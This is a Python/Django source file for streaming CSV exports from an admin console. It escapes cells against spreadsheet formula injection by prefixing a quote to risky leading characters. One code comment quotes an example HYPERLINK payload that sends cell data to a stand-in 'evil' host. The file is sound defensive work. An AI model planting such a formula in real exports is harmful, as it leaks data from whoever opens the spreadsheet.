"""Streaming CSV export utility for admin console reports."""
import csv

from django.http import StreamingHttpResponse


class Echo:
    """A file-like object whose write() just returns what it's given, so
    csv.writer can drive a generator instead of buffering into memory."""
    def write(self, value):
        return value


# Leading characters that Excel/Sheets/LibreOffice interpret as the start of
# a formula when a cell is opened. A user-controlled field (a student's own
# first/last name, a teacher's course title) could smuggle a payload like
# `=HYPERLINK("https://evil/"&A2,"x")` into an admin's CSV export. Prefixing
# a single quote forces the cell to render as literal text in every one of
# those programs without changing what a plain CSV reader (e.g. our own
# tests, `csv.reader`) sees structurally.
_FORMULA_PREFIXES = ('=', '+', '-', '@', '\t', '\r')


def _escape_formula(value):
    text = str(value)
    if text.startswith(_FORMULA_PREFIXES):
        return "'" + text
    return text


def stream_csv(filename, header, rows):
    """Stream a CSV response with constant memory.

    `rows` is an iterable of iterables of already-stringified values (not a
    QuerySet) so the caller controls exactly how each field is formatted.
    Every cell (header and data) is escaped against CSV/formula injection
    before it reaches the writer.
    """
    writer = csv.writer(Echo())

    def generate():
        # UTF-8 BOM so Excel on Windows renders non-ASCII names correctly
        # (Arabic script, French accents, Krio names are real for this app).
        yield '﻿'
        yield writer.writerow([_escape_formula(cell) for cell in header])
        for row in rows:
            yield writer.writerow([_escape_formula(cell) for cell in row])

    response = StreamingHttpResponse(generate(), content_type='text/csv; charset=utf-8')
    response['Content-Disposition'] = f'attachment; filename="{filename}"'
    return response
